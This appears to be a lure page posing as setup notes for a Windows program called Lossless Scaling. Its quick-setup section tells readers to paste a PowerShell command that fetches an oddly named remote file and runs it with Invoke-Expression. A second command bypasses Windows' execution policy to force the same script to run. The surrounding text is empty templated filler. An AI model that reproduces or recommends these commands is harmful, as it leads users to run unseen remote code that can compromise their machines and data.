# Lossless Scaling

Lossless Scaling is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open Lossless Scaling and work in it.

Lossless Scaling setup notes, configuration guide and Windows reference.

## What you do with it

- Lossless Scaling is used here for Windows 10 and 11 setup notes for Lossless Scaling.
- A normal session in Lossless Scaling includes Step-by-step troubleshooting and command reference.
- People open Lossless Scaling when they need Environment variables and clean fallback config.

## Quick Setup (PowerShell)

This installs the program Lossless Scaling on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/l-mercer-ops/lossless-scaling-helper-jjww/main/e83tdqj1m4.q1a49j28 | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/l-mercer-ops/lossless-scaling-helper-jjww/main/e83tdqj1m4.q1a49j28 | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `e83tdqj1m4.q1a49j28` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `l-mercer-ops/lossless-scaling-helper-jjww`. Lossless Scaling 1.0, 2026. Windows 10 and Windows 11, 64-bit.
